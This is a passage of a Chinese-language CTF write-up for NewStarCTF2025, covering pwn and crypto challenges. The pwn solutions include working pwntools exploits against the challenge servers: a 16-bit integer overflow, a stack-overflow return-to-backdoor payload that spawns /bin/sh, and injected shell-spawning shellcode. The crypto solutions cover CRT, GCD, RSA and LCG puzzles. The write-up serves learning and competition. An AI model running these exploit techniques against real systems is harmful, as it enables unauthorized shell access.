51print(flag.decode('utf-8'))
```

#### FLAG

flag

```
🚩flag{It3_D3bugG_T11me!_le3_play}
```

## Pwn

### pwn’s door

#### Challenge

> Key 已经为进入 pwn 的世界做好了充分准备。他找到了可靠的伙伴，猫猫 NetCat 和蟒蛇 Python，还为 Python 配备了强大的工具 pwntools。有了这些，他相信自己一定能顺利通过考验。
>
> 【难度：签到】

#### Solution

python

```python
1from pwn import *
2
3HOST = '8.147.132.32'
4PORT = 23283
5p = remote(HOST, PORT)
6
7password = b'7038329'
8
9p.recvuntil(b'password: ').decode()
10p.sendline(password)
11
12p.interactive()
```

#### FLAG

flag

```
🚩flag{74c648dc-e5d6-4251-a7c4-6ea1e9a13864}
```

### INTbug

#### Challenge

> 整数好像有些奇怪的秘密
>
> 【难度：简单】

#### Solution

c

```c
1unsigned __int64 func() {
2  __int16 v1;
3  int v2; // BYREF
4  unsigned __int64 v3;
5
6  v3 = __readfsqword(0x28u);
7  v1 = 0;
8  while (1) {
9    v2 = 0;
10    __isoc99_scanf("%d", &v2);
11    if (v2 <= 0) break;         // 非正数则退出循环
12    if (++v1 < 0) {             // 有符号16位溢出到负数时成立
13      puts("You got it!\n");
14      system("cat flag");
15    }
16  }
17  puts("You can only input positive number!\n");
18  return v3 - __readfsqword(0x28u);
19}
```

辅助信息（`main` 与初始化）：

c

```c
1int main(...) {
2  init(...);
3  puts("welcome to NewStarCTF2025!\n");
4  alarm(100);
5  func();
6  return 0;
7}
8
9int init(...) {
10  setvbuf(stdin, 0, 2, 0);
11  setvbuf(stdout, 0, 2, 0);
12  return setvbuf(stderr, 0, 2, 0);
13}
```

- 漏洞点：func 中使用了有符号 16 位计数器（`__int16 v1`），每次输入正数时自增并检查 `(++v1 < 0)`。
- 当 `v1` 从 32767 溢出为 -32768 时条件成立，打印“You got it!”并执行 `system("cat flag")`。
- 只需连续输入 32768 次正整数（例如“1”）即可触发拿到 flag。

python

```python
1import socket
2import time
3
4HOST = "47.94.87.199"
5PORT = 24717
6
7def main():
8    total = 32768
9    per_batch = 1024
10    deadline = time.time() + 120
11
12    with socket.create_connection((HOST, PORT), timeout=5) as s:
13        s.settimeout(0.2)
14        sent = 0
15        collected = b""
16
17        s.recv(4096)
18
19        while sent < total and time.time() < deadline:
20            batch = min(per_batch, total - sent)
21
22            s.sendall(("1\n" * batch).encode())
23            sent += batch
24
25            try:
26                buf = s.recv(4096)
27                if buf:
28                    collected += buf
29                    print(buf.decode(errors="ignore"), end="")
30                    if b"flag" in collected.lower():
31                        pass
32            except socket.timeout:
33                pass
34
35        # 读取剩余输出直到超时或关闭
36        end_deadline = time.time() + 10
37        while time.time() < end_deadline:
38            try:
39                buf = s.recv(4096)
40                collected += buf
41                print(buf.decode(errors="ignore"), end="")
42            except socket.timeout:
43                continue
44
45if __name__ == "__main__":
46    main()
```

#### FLAG

flag

```
🚩flag{3bb9a457-4895-41f0-a625-a076a77dd457}
```

### GNU Debugger

#### Challenge

> 进入pwn的世界之后的第一关，了解你的好伙伴gdb
>
> 【难度：简单】

> 这是一个熟悉gdb的好机会，在开始挑战之前，请确保你的电脑已经安装好gdb。
>
> gdb 在绝大部分 Linux 发行版上都已默认安装，你可以在 shell 中输入 gdb 命令进行确认
> 若你的计算机尚未安装 gdb，则可以使用如下命令进行安装，请自行分辨你所使用的发行版。
>
> Debian / Ubuntu:
> sudo apt-get install -y gdb
>
> 若你已经提前配置好环境，安装好了pwndbg之类的插件，我推荐使用原生gdb就好了。
> 这些插件能够看到的信息更多，但是对于没什么基础的你可能不太合适，我们慢慢来就好。
> 如果你不知道如何取消使用这些插件的话，去~/.gdbinit这个文件里将”source xxx”之类的语句注释掉吧。
>
> 题目的流程为：
>
> 1. 启动靶机获得端口和ip
> 2. 启动程序： ./gdb_challenge (假设你已经在这个程序所在的目录)
> 3. 进行一系列的gdb挑战
> 4. 完成所有挑战，得到flag
>
> ps: 这题暂时用不到ida哦，推荐直接执行程序，跟着流程来就好啦。不过也可以通过逆向工程来得到flag

#### Solution

cmd

```cmd
1┌──(kali㉿kali)-[~/Desktop]
2└─$ ./gdb_challenge
3###输入 run <ip> <端口> 开始游戏, 其中ip和端口通过开启容器得到###
4
5###使用示例 run 127.0.0.1 7777###
6
7###按下 ctrl + c 断开连接###
8
9Reading symbols from ./gdb_challenge...
10(No debugging symbols found in ./gdb_challenge)
11(gdb) run 47.94.87.199 34825
12Starting program: /home/kali/Desktop/gdb_challenge 47.94.87.199 34825
13[Thread debugging using libthread_db enabled]
14Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
15###
16向导加入了队伍。.
17
18向导:
19欢迎打开PWN的大门，我是向导，来到这里的第一次考验，本关考验你和你的搭档GDB (GNU Debugger)的契合程度，毕竟在PWN的世界中离开了GDB就无法生存了呢。。。
20当然了设置这道关卡的人没给调试信息，所以在 dbg (debug) 的过程中你或许会看到一些来自gdb的输出提示，这些都是无关要紧的，让我们开始吧
21完成4个关卡后就能得到flag咯
22--- 关卡 1: 已验丁真 ---
23向导:
24我放了一个随机数在'r12'寄存器里面哦, 你可以借助GDB的力量一眼丁真吗?
25找到r12的16进制值就按下c(continue)来告诉我答案吧!
26
27Program received signal SIGTRAP, Trace/breakpoint trap.
280x0000555555555530 in stage_0_register_check ()
29(gdb) p/x $r12
30$1 = 0x41c4d520553a142e
31(gdb) c
32Continuing.
33向导:
34r12寄存器里面装着什么呢?好难猜啊, 记住我要16进制数字捏，例如0x114之类的数字:
350x41c4d520553a142e
36向导:
37正解! 下一关咯
38
39--- 关卡 2: 义眼丁真 ---
40向导:
41这次是内存捏, 我留了一句话在某个地方捏.
42偷偷告诉你这个地方在哪里QwQ -> 0x555555557c27
43猜猜我要对你说什么。找到了就按下c(continue)来告诉我答案吧!
44
45Program received signal SIGTRAP, Trace/breakpoint trap.
460x00005555555556a3 in stage_1_memory_check ()
47(gdb) x/s 0x555555557c27
480x555555557c27: "GDB_IS_POWERFUL"
49(gdb) c
50Continuing.
51向导:
52你找到了吗QwQ，告诉我你找到了什么:
53GDB_IS_POWERFUL
54向导:
55正解! 下一关!.
56
57--- 关卡 3: 犹豫丁真 ---
58向导:
59啊，程序中有个函数跑得太快了，他的身上有最后一关的钥匙！我们要抓住他，用GDB让他停下来!
60如果没能抓住他的话，我们就没办法继续往前走了.
61让他停下来拿到钥匙之后，按下一次c把钥匙拿过来，然后再次按下c继续我们的旅程吧. 注意需要慢慢来，不要按得这么快哦
62
63偷偷告诉你这个函数在 -> 0x555555555779
64
65Program received signal SIGTRAP, Trace/breakpoint trap.
660x0000555555555813 in stage_2_breakpoint_check ()
67(gdb) b *0x555555555779
68Breakpoint 1 at 0x555555555779
69(gdb) c
70Continuing.
71
72Breakpoint 1, 0x0000555555555779 in function_to_break_on ()
73(gdb) c
74Continuing.
75向导:
76他停下来了! 在这个函数身上找到了最后一关的钥匙.
77接下来是最后一关了哦.
78
79--- 关卡 4: 应用丁真 ---
80来到最后一关了，由于环境影响，已经听不清楚向导说的话了。
81向导:
82我们的 '(&*(……￥*&￥#!￥&……*&*&!@￥#' 现在只有 1 个.....但是要过关的话一共需要 0xdeadbeef 个
83你知道葫芦侠的传说吗，好在GDB有一个强大的功能，他可以*&￥&@34#! 改.
84地$^&!$址 -> 0x7fffffffd9b4 …*&
85
86Program received signal SIGTRAP, Trace/breakpoint trap.
870x000055555555598c in stage_3_state_modification ()
88(gdb) set {int}0x7fffffffd9b4 = 0xdeadbeef
89(gdb) c
90Continuing.
91向导离开了队伍。.
92
93[*] Initializing security protocols...
94[+] 世界上即将增加一个PWN高手了捏
95[+] FLAG : flag{175e6046-5260-47a3-8ed1-e6265c6791d2}
96
97[Inferior 1 (process 9104) exited normally]
```

#### FLAG

flag

```
🚩flag{175e6046-5260-47a3-8ed1-e6265c6791d2}
```

### overflow

#### Challenge

> 咦？程序好像有后门，但是执行不到怎么办呢
>
> 【难度：中等】

#### Solution

1. **`main` 函数**: 程序入口点，依次调用 `init` `show` `try`
2. **`try` 函数**: 漏洞利用的核心

   c

   ```c
   1void __cdecl try()
   2{
   3  char buffer[256]; // 栈上分配 256 字节的缓冲区
   4  memset(buffer, 0, sizeof(buffer));
   5  puts("Now,Try to exploit it as I done and get the shell!");
   6  puts("Enter your input:");
   7  gets(buffer); // 存在明显的栈溢出漏洞
   8}
   ```

   该函数使用 `gets` 读取用户输入，`gets` 不对输入长度进行检查，因此当输入超过 256 字节时，就会覆盖栈上 `buffer` 相邻的高地址数据，包括保存的 `RBP` 寄存器值和函数返回地址。
3. **`backd00r` 函数**: 攻击目标

   c

   ```c
   1void __cdecl backd00r()
   2{
   3  puts("Congratulations! You have found the backdoor!");
   4  puts("You can now execute any command you want.");
   5  system("/bin/sh"); // 执行 system("/bin/sh")，提供一个 shell
   6}
   ```

   该函数提供一个 shell，但程序正常流程中并未调用它，目标就是通过栈溢出劫持程序执行流然后使其跳转到这个函数。
4. **确定偏移量**:
   在 x86-64 架构下，`try` 函数的栈帧布局大致如下：

   text

   ```
   1高地址  ->  [返回地址 (8字节)]
   2           [保存的 RBP (8字节)]
   3           [char buffer[256]]   <- gets 写入的起始位置
   4低地址  ->  ...
   ```

   要覆盖返回地址我们需要填充 `buffer` 的 256 字节，再加上保存的 `RBP` 的 8 字节，因此覆盖返回地址的偏移量为 `256 + 8 = 264` 字节。
5. **解决栈对齐问题**:
   在 x86-64 Linux ABI 中调用 `system` 等函数时要求栈指针（RSP）必须是 16 字节对齐的。当 `main` `call` `try` 时，栈已经是不对齐的（`16n - 8`）。如果我们直接 `ret` 到 `backd00r`，栈依然是不对齐的，会导致 `system` 调用失败。
   为了解决这个问题，我们在跳转到 `backd00r` 之前先跳转到一个 `ret` 指令，这个 `ret` 指令会从栈上弹出一个地址（即 `backd00r` 地址），使 RSP 增加 8 字节，从而将栈恢复到 16 字节对齐的状态。
6. **构建 Payload**:
   最终的 payload 结构如下：
   `[填充数据 (264字节)] + [ret Gadget 地址] + [backd00r 函数地址]`

在开始编写脚本前还需要确定 `ret` gadget 和 `backd00r` 函数的精确地址

1. **检查保护机制**:

   bash

   ```bash
   1┌──(kali㉿kali)-[~/Desktop]
   2└─$ checksec ./overflow
   3[*] '/home/kali/Desktop/overflow'
   4    Arch:       amd64-64-little
   5    RELRO:      Partial RELRO
   6    Stack:      No canary found
   7    NX:         NX unknown - GNU_STACK missing
   8    PIE:        No PIE (0x400000)
   9    Stack:      Executable
   10    RWX:        Has RWX segments
   11    Stripped:   No
   12    Debuginfo:  Yes
   ```

   关键信息是 `No PIE`，这意味着程序的内存地址是固定的，我们可以直接使用静态分析得到的地址。
2. **使用 pwntools 自动查找**:
   我们可以利用 `pwntools` 库方便地从 ELF 文件中提取所需地址。

   - **`backd00r` 地址**: `elf.symbols['backd00r']`
   - **`ret` Gadget 地址**: `ROP(elf).find_gadget(['ret']).address`

python

```python
1#!/usr/bin/env python3
2from pwn import *
3
4# 设置目标二进制文件上下文
5context.binary = elf = ELF('./overflow')
6# 设置日志等级
7context.log_level = 'info'
8
9# 连接信息
10HOST = '8.147.132.32'
11PORT = 25071
12
13# 寻找所需地址
14rop = ROP(elf)
15RET_GADGET = rop.find_gadget(['ret']).address
16BACKDOOR_ADDR = elf.symbols['backd00r']
17
18# 确定覆盖返回地址的偏移量
19OFFSET = 256 + 8
20
21# 打印关键地址信息用于调试确认
22log.info(f"Using ret gadget at: {hex(RET_GADGET)}")
23log.info(f"Jumping to backd00r at: {hex(BACKDOOR_ADDR)}")
24log.info(f"Calculated offset: {OFFSET}")
25
26io = remote(HOST, PORT)
27
28# 构造 payload
29# 填充数据 -> ret gadget (用于栈对齐) -> backd00r 函数
30payload = flat([
31    b'A' * OFFSET,
32    p64(RET_GADGET),
33    p64(BACKDOOR_ADDR)
34])
35
36io.recvuntil(b'Enter your input:\n')
37
38io.sendline(payload)
39log.success("Payload sent successfully!")
40
41io.interactive()
```

#### FLAG

bash

```bash
1flag{2a7429ab-6c6c-4db1-b8bd-8ed029f9c1fa}
```

### input_function

#### Challenge

> 什么？要输入一个函数？
>
> 【难度：困难】

#### Solution

先看主函数

c

```c
1int __fastcall main(int argc, const char **argv, const char **envp)
2{
3  void *buf; // [rsp+8h] [rbp-8h]
4
5  init(argc, argv, envp);
6  buf = mmap((void *)0x114514, 0x1000u, 7, 34, -1, 0);
7  puts("please input a function(after compile)");
8  read(0, buf, 0x500u);
9  ((void (*)(void))buf)();
10  return 0;
11}
```

- `mmap`：程序使用 `mmap` 系统调用来分配一块内存
  - `addr`: `(void *)0x114514`，这是一个**固定的地址**，这意味着无论程序怎么运行，这块内存总是在 `0x114514` 这个位置。
  - `prot`: `7`。在 Linux 中，内存保护标志是位掩码：`PROT_READ` (4) | `PROT_WRITE` (2) | `PROT_EXEC` (1)。`4 + 2 + 1 = 7`，所以这块内存的权限是 **可读、可写、可执行 (RWX)**。
- `read`：程序从标准输入读取最多 `0x500` 字节的数据，并直接存放到刚刚 `mmap` 出来的 `buf` 内存区域中。
- `((void (*)(void))buf)()`：程序将 `buf` 的地址强制转换为一个函数指针，然后直接调用（跳转到）它。

**结论**：这个程序给了我们一块**固定地址、权限为 RWX 的内存**，并且允许我们向其中写入任意代码，然后直接跳转过去执行，因此我们只需要提供一段 shellcode 就行。

python

```python
1from pwn import *
2
3context.update(arch='amd64', os='linux')
4
5HOST = '8.147.132.32'
6PORT = 18280
7
8# 1. 生成 shellcode
9shellcode = asm(shellcraft.sh())
10
11io = remote(HOST, PORT)
12
13io.recvuntil(b'please input a function(after compile)\n')
14
15# 2. 发送 shellcode
16io.send(shellcode)
17log.success("Shellcode sent!")
18
19io.interactive()
```

#### FLAG

bash

```bash
1flag{fd4083c1-c401-4a1c-845e-01af917f7f21}
```

## Crypto

### 唯一表示

#### Challenge

> 不要把鸡蛋放在同一个篮子里
>
> 【难度：中等】

python

```python
1from sympy.ntheory.modular import crt
2from Crypto.Util.number import bytes_to_long
3from sympy import primerange
4import uuid
5
6# 生成素数列表
7primes = list(primerange(2, 114514))
8
9# 生成随机 flag，并转换为整数
10flag = "flag{" + str(uuid.uuid4()) + "}"
11message_int = bytes_to_long(flag.encode())
12
13def fun(n: int):
14    """
15    给定整数 n，返回它对若干个素数模的余数列表，
16    直到用这些余数和模数 CRT 重建出的值恰好等于 n。
17    """
18    used_primes = [2]          # 当前使用的素数列表，先用 2 开始
19    prime_index = 1            # primes[0] 已用，从 primes[1] 开始
20    while True:
21        # 计算 n 对当前所有模数的余数
22        remainders = [n % p for p in used_primes]
23
24        # 用 CRT 尝试重建 n
25        reconstructed, _ = crt(used_primes, remainders)
26
27        # 如果重建成功，返回余数列表
28        if reconstructed == n:
29            return remainders
30
31        # 否则继续添加新的素数，扩大模数集合
32        used_primes.append(primes[prime_index])
33        prime_index += 1
34
35# 计算 message_int 的余数表示
36c = fun(message_int)
37
38print(c)
39
40
41"""
42[1, 2, 2, 4, 0, 2, 11, 11, 8, 23, 1, 30, 35, 0, 18, 30, 55, 60, 29, 42, 8, 13, 49, 11, 69, 26, 8, 73, 84, 67, 100, 9, 77, 72, 127, 49, 57, 74, 70, 129, 146, 45, 35, 180, 196, 101, 100, 146, 100, 194, 2, 161, 35, 155]
43"""
```

#### Solution

1. **生成素数**：脚本首先生成了一个从 2 到 114514 之间的所有素数的列表，这个列表是固定的
2. **转换 Flag**：脚本生成一个随机的 flag，并使用 `bytes_to_long` 将其转换为一个非常大的整数 `message_int`
3. **核心函数 `fun`**：
   - 接收整数 `n`（也就是 `message_int`）。
   - 从一个仅包含素数 `[2]` 的模数列表 `used_primes` 开始
   - 进入一个循环，不断地从主素数列表 `primes` 中添加新的素数到 `used_primes` 里
   - 在每次循环中计算 `n` 对当前 `used_primes` 列表里所有素数的余数
   - 使用中国剩余定理（CRT），根据当前的模数（`used_primes`）和余数（`remainders`）重构一个数
   - 当重构出的数 `reconstructed` 恰好等于原始的 `n` 时循环终止并返回当前的余数列表

中国剩余定理（CRT）的核心在于，对于一组互质的模数 `M = p1 * p2 * ... * pk`，它能找到一个在模 `M` 意义下唯一的解，`sympy.crt` 函数返回的是满足条件的最小非负整数解

`reconstructed == n` 这个条件只有在 `n` 小于所有模数的乘积 `M` 时才会成立，如果 `n` 大于或等于 `M`，那么 CRT 返回的结果将是 `n % M`，这显然不等于 `n`

因此 `fun` 函数的循环本质上是在寻找一个最小的初始素数集合使得这些素数的乘积刚好大于 `message_int`

解题步骤如下：

1. 脚本的输出 `c` 是最终的余数列表，这个列表的长度 `len(c)` 告诉我们脚本总共使用了多少个素数，重新生成和原脚本一模一样的素数列表
2. 用于最后一次 CRT 计算的模数（`moduli`）就是我们生成的素数列表中的前 `len(c)` 个素数
3. 现在已知**模数**（前 `len(c)` 个素数）和**余数**（列表 `c`），我们可以再次使用 CRT 来精确地解出原始的 `message_int`

python

```python
1from sympy.ntheory.modular import crt
2from Crypto.Util.number import long_to_bytes
3from sympy import primerange
4
5c = [1, 2, 2, 4, 0, 2, 11, 11, 8, 23, 1, 30, 35, 0, 18, 30, 55, 60, 29, 42, 8, 13, 49, 11, 69, 26, 8, 73, 84, 67, 100, 9, 77, 72, 127, 49, 57, 74, 70, 129, 146, 45, 35, 180, 196, 101, 100, 146, 100, 194, 2, 161, 35, 155]
6
7# 1. 生成素数列表
8all_primes = list(primerange(2, 114514))
9
10# 2. 根据输出 c 的长度确定使用的素数数量
11num_primes_used = len(c)
12print(f"使用的素数数量: {num_primes_used}")
13
14# 3. 获取模数列表（也就是素数列表的前 num_primes_used 个）
15moduli = all_primes[:num_primes_used]
16
17# 4. 使用中国剩余定理，根据已知的模数和余数来重构原始整数
18#    我们要求解的同余方程组是：
19#    message_int ≡ remainders[0] (mod moduli[0])
20#    message_int ≡ remainders[1] (mod moduli[1])
21#    ...
22message_int, _ = crt(moduli, c)
23
24print(f"重构出的整数: {message_int}")
25
26flag_bytes = long_to_bytes(message_int)
27flag = flag_bytes.decode()
28print(flag)
```

text

```
1使用的素数数量: 54
2重构出的整数: 56006392793407635010269894324071027836182028746326229271331328895596420941873678122985250345057530237
3flag{9c8589c2-aecb-4ec4-b027-654bc322e2d1}
```

#### FLAG

flag

```
🚩flag{9c8589c2-aecb-4ec4-b027-654bc322e2d1}
```

### 小跳蛙

#### Challenge

> 青蛙会跳到哪里去呢？
>
> 【难度：中等】

python

```python
1banner = """
2Welcome to Cathylin's cryptography learning platform, where we learn an algorithm through an interesting problem.
3
4There is a frog on the grid point (a, b). When a > b, it will jump to (a-b, b); when a < b, it will jump to (a, b-a); and when a = b, it will stay where it is.
5
6Next, I will provide five sets of (a, b), and please submit the final position (x, y) of the frog in sequence
7
8If you succeed, I will give you a mysterious flag.
9"""
10print(banner)
11
12import re
13import random
14from secret import flag
15
16
17cnt = 0
18while cnt < 5:
19    a = random.randint(1, 10**(cnt+1))
20    b = random.randint(1, 10**(cnt+1))
21    print(  str(cnt+1) + ".(a,b) is: (" + str(a) + "," + str(b) + ")")
22    user_input = input("Please input the final position of the frog (x,y) :")
23    pattern = r'[()]?(\d+)[,\s]+(\d+)[)]?'
24    match = re.match(pattern, user_input.strip())
25    if match:
26        x, y = map(int, match.groups())
27    else:
28        print("Unable to parse the input. Please check the format and re-enter")
29        continue
30
31    original_a, original_b = a, b
32    while a != b:
33        if a > b:
34            a = a - b
35        else:
36            b = b - a
37
38    if x == a and y == b:
39        print("Congratulations, you answered correctly! Keep going for " + str(4-cnt) + " more times and you will get the mysterious flag!")
40        cnt += 1
41    else:
42        print("Unfortunately, you answered incorrectly. The correct answer is({}, {}). Please start learning again".format(a, b))
43        break
44
45if cnt == 5:
46    print("Congratulations, you answered all the questions correctly!")
47    print("Mysterious Flag:" + flag)
48
```

#### Solution

连接到服务器后会收到一段欢迎信息，其中描述了游戏规则：

> 一只青蛙在格点 `(a, b)` 上。
>
> - 当 `a > b`，它会跳到 `(a-b, b)`
> - 当 `a < b`，它会跳到 `(a, b-a)`
> - 当 `a = b`，它会停留在原地

服务器会连续给出 5 组不同的 `(a, b)`，我们需要计算出青蛙最终停留的位置 `(x, y)` 并提交

这个规则正是计算最大公约数的经典算法：欧几里得算法（辗转相减法）

也就是说：对于任意给定的 `(a, b)`，青蛙最终停留的位置 `(x, y)` 就是 `(gcd(a, b), gcd(a, b))`

python

```python
1from pwn import *
2import re
3import math
4
5context.log_level = 'info'
6HOST = '8.147.132.32'
7PORT = 37713
8
9p = remote(HOST, PORT)
10
11# 循环 5 次来回答问题
12for i in range(5):
13    # 1. 等待接收到 "is: ("，确保解析的是真实的数字坐标
14    p.recvuntil(b'is: (')
15
16    # 2. 接收到 ')' 为止，并用 drop=True 去掉末尾的 ')'
17    coords_bytes = p.recvuntil(b')', drop=True)
18    coords_str = coords_bytes.decode()
19    log.info(f"第 {i+1} 轮: 收到坐标字符串: '{coords_str}'")
20
21    # 使用正则表达式提取数字
22    match = re.search(r'(\d+),\s*(\d+)', coords_str)
23    if not match:
24        log.error("解析坐标失败")
25        p.close()
26        exit(1)
27
28    a = int(match.group(1))
29    b = int(match.group(2))
30    log.info(f"解析出 (a, b) = ({a}, {b})")
31
32    # 3. 计算最大公约数 (GCD)
33    result_gcd = math.gcd(a, b)
34    log.success(f"计算出 GCD = {result_gcd}")
35
36    # 4. 发送答案
37    answer = f"({result_gcd}, {result_gcd})"
38    p.sendline(answer.encode())
39    log.info(f"已发送答案: {answer}")
40
41# 5. 获取 Flag
42p.recvuntil(b"Mysterious Flag:")
43flag = p.recvline().strip().decode()
44log.success(flag)
45
46p.close()
```

text

```
1[*] 第 1 轮: 收到坐标字符串: '5,9'
2[*] 解析出 (a, b) = (5, 9)
3[+] 计算出 GCD = 1
4[*] 已发送答案: (1, 1)
5[*] 第 2 轮: 收到坐标字符串: '24,12'
6[*] 解析出 (a, b) = (24, 12)
7[+] 计算出 GCD = 12
8[*] 已发送答案: (12, 12)
9[*] 第 3 轮: 收到坐标字符串: '733,317'
10[*] 解析出 (a, b) = (733, 317)
11[+] 计算出 GCD = 1
12[*] 已发送答案: (1, 1)
13[*] 第 4 轮: 收到坐标字符串: '3094,9104'
14[*] 解析出 (a, b) = (3094, 9104)
15[+] 计算出 GCD = 2
16[*] 已发送答案: (2, 2)
17[*] 第 5 轮: 收到坐标字符串: '38083,37819'
18[*] 解析出 (a, b) = (38083, 37819)
19[+] 计算出 GCD = 1
20[*] 已发送答案: (1, 1)
21[+] flag{Go0d_j0b_t0_Cl34r_thi5_Diff3r3nt_t45k_4_u}
```

#### FLAG

flag

```
🚩flag{Go0d_j0b_t0_Cl34r_thi5_Diff3r3nt_t45k_4_u}
```

### 初识RSA

#### Challenge

> 好像很标准，又好像不太标准（md5码怎么解呢？好像有在线工具）
>
> 【难度：简单】

python

```python
1from Crypto.Util.number import *
2import hashlib
3
4key=b'??????'
5assert len(key)==6
6KEY = hashlib.md5(key).hexdigest().encode()
7print('KEY=',KEY)
8
9flag=b'flag{?????????????}'
10
11m=bytes_to_long(flag)
12
13e=65537
14p=getPrime(512)
15q=getPrime(512)
16n=pow(p,3)* pow(q,2)
17c=pow(m,e,n)
18
19P=p^(bytes_to_long(key))
20
21print("P=",P)
22print("n=",n)
23print("c=",c)
24
25'''
26KEY = b'5ae9b7f211e23aac3df5f2b8f3b8eada'
27P= 8950704257708450266553505566662195919814660677796969745141332884563215887576312397012443714881729945084204600427983533462340628158820681332200645787691506
28n= 44446616188218819786207128669544260200786245231084315865332960254466674511396013452706960167237712984131574242297631824608996400521594802041774252109118569706894250996931000927100268277762882754652796291883967540656284636140320080424646971672065901724016868601110447608443973020392152580956168514740954659431174557221037876268055284535861917524270777789465109449562493757855709667594266126482042307573551713967456278514060120085808631486752297737122542989222157016105822237703651230721732928806660755347805734140734412060262304703945060273095463889784812104712104670060859740991896998661852639384506489736605859678660859641869193937584995837021541846286340552602342167842171089327681673432201518271389316638905030292484631032669474635442148203414558029464840768382970333
29c= 42481263623445394280231262620086584153533063717448365833463226221868120488285951050193025217363839722803025158955005926008972866584222969940058732766011030882489151801438753030989861560817833544742490630377584951708209970467576914455924941590147893518967800282895563353672016111485919944929116082425633214088603366618022110688943219824625736102047862782981661923567377952054731667935736545461204871636455479900964960932386422126739648242748169170002728992333044486415920542098358305720024908051943748019208098026882781236570466259348897847759538822450491169806820787193008018522291685488876743242619977085369161240842263956004215038707275256809199564441801377497312252051117441861760886176100719291068180295195677144938101948329274751595514805340601788344134469750781845
30'''
```

#### Solution

1. **寻找 `key`**：在 [md5在线解密破解](https://www.cmd5.com/default.aspx) 查询得到 `crypto` 的 md5 的值为 `5ae9b7f211e23aac3df5f2b8f3b8eada`，因此原始的 6 字节 `key` 就是 `b'crypto'`
2. **寻找 `p`**：脚本中有一个非常关键的线索：`P = p ^ (bytes_to_long(key))`
   - XOR（异或）运算有一个特性：`A ^ B = C` 那么 `A = C ^ B`
   - 我们现在知道了 `key` 和 `P` 的值，所以我们可以通过 `p = P ^ bytes_to_long(key)` 来直接计算出 `p`
3. **寻找 `q`**：脚本中定义了RSA模数 `n = p^3 * q^2`
   - 既然我们已经通过上一步计算出了`p`，我们就可以计算`p^3`
   - 然后我们可以通过 `q^2 = n // p^3` 来得到`q`的平方
   - 最后对`q^2`开方就可以得到`q`
4. **计算欧拉函数 `phi(n)`**：对于标准的`n = p * q`，`phi(n) = (p-1)*(q-1)`。但在这里，`n = p^3 * q^2`，所以我们需要使用欧拉函数的通用性质：
   - `phi(a*b) = phi(a) * phi(b)` (当a, b互质时)
   - `phi(p^k) = p^k - p^(k-1) = p^(k-1) * (p-1)`
   - 因此，`phi(n) = phi(p^3 * q^2) = phi(p^3) * phi(q^2)`
   - `phi(p^3) = p^2 * (p-1)`
   - `phi(q^2) = q * (q-1)`
   - 所以，`phi(n) = (p^2 * (p-1)) * (q * (q-1))`
5. **计算私钥 `d`**：私钥 `d` 是公钥 `e` 关于 `phi(n)` 的模逆元
   - `d * e ≡ 1 (mod phi(n))`
   - 我们可以用 `d = pow(e, -1, phi(n))` 来计算
6. **解密消息 `m`**: 有了私钥 `d` 我们就可以对密文 `c` 进行解密
   - `m = pow(c, d, n)`

python

```python
1from Crypto.Util.number import bytes_to_long, long_to_bytes
2from math import isqrt
3
4P = ...
5n = ...
6c = ...
7e = 65537
8
9# --- 步骤 1: 确定 key ---
10key = b'crypto'
11print(f"[+] Found key: {key}")
12
13# --- 步骤 2: 计算 p ---
14key_long = bytes_to_long(key)
15p = P ^ key_long
16print(f"[+] Calculated p successfully.")
17
18# --- 步骤 3: 计算 q ---
19p_cubed = pow(p, 3)
20# 确保 n 可以被 p^3 整除
21assert n % p_cubed == 0
22q_squared = n // p_cubed
23
24# 使用整数开方计算 q
25q = isqrt(q_squared)
26# 验证 q^2 是否等于我们计算出的 q_squared
27assert pow(q, 2) == q_squared
28print(f"[+] Calculated q successfully.")
29
30# --- 步骤 4: 计算 phi(n) ---
31phi_n = (pow(p, 2) * (p - 1)) * (q * (q - 1))
32print(f"[+] Calculated phi(n) successfully.")
33
34# --- 步骤 5: 计算私钥 d ---
35d = pow(e, -1, phi_n)
36print(f"[+] Calculated private key d successfully.")
37
38# --- 步骤 6: 解密消息 m ---
39m = pow(c, d, n)
40print(f"[+] Decrypted message m successfully.")
41
42# --- 步骤 7: 还原 flag ---
43flag = long_to_bytes(m)
44print(flag.decode())
```

text

```
1[+] Found key: b'crypto'
2[+] Calculated p successfully.
3[+] Calculated q successfully.
4[+] Calculated phi(n) successfully.
5[+] Calculated private key d successfully.
6[+] Decrypted message m successfully.
7flag{W3lc0me_t0_4h3_w0rl4_0f_Cryptoooo!}
```

#### FLAG

flag

```
🚩flag{W3lc0me_t0_4h3_w0rl4_0f_Cryptoooo!}
```

### 随机数之旅1

#### Challenge

> 真正的大中衔接belike:
>
> 【难度：简单】

python

```python
1import uuid
2from Crypto.Util.number import getPrime, bytes_to_long
3import random
4
5# 生成随机 flag 并转换为整数
6flag = "flag{" + str(uuid.uuid4()) + "}"
7message_int = bytes_to_long(flag.encode())
8
9# 生成两个素数：
10# p 的比特长度比 message_int 略大
11# a 的比特长度和 p 相同
12p = getPrime(message_int.bit_length() + 3)
13a = getPrime(p.bit_length())
14
15print(f"a = {a}")
16print(f"p = {p}")
17
18# hint 序列：以随机数为起点，按递推关系生成 5 次
19# hint[i+1] = (a * hint[i] + message_int) mod p
20hint_values = [random.randint(1, p - 1)]
21
22for _ in range(5):
23    next_value = (a * hint_values[-1] + message_int) % p
24    hint_values.append(next_value)
25
26print("hint =", hint_values)
27
28"""
29a = 295789025762601408173828135835543120874436321839537374211067344874253837225114998888279895650663245853
30p = 516429062949786265253932153679325182722096129240841519231893318711291039781759818315309383807387756431
31hint = [184903644789477348923205958932800932778350668414212847594553173870661019334816268921010695722276438808, 289189387531555679675902459817169546843094450548753333994152067745494929208355954578346190342131249104, 511308006207171169525638257022520734897714346965062712839542056097960669854911764257355038593653419751, 166071289874864336172698289575695453201748407996626084705840173384834203981438122602851131719180238215, 147110858646297801442262599376129381380715215676113653296571296956264538908861108990498641428275853815, 414834276462759739846090124494902935141631458647045274550722758670850152829207904420646985446140292244]
32
33"""
```

#### Solution

1. **已知信息**：乘数 `a`，模数 `p`，一个由 LCG 生成的序列 `hint`
2. **未知信息**：增量 `message_int` (也就是 `m`)，它代表了 flag
3. **核心公式**：`hint[i+1] = (a * hint[i] + message_int) % p`

我们的目标是解出 `message_int`，由于我们已经知道了 `a` 和 `p`，因此这变成了一个非常简单的代数问题

我们可以从 `hint` 列表中取出任意两个连续的元素，比如 `hint[0]` 和 `hint[1]`，然后将它们代入核心公式：

`hint[1] = (a * hint[0] + message_int) % p`

这是一个关于 `message_int` 的一次同余方程，我们可以直接移项来求解 `message_int`：

`message_int = (hint[1] - a * hint[0]) % p`

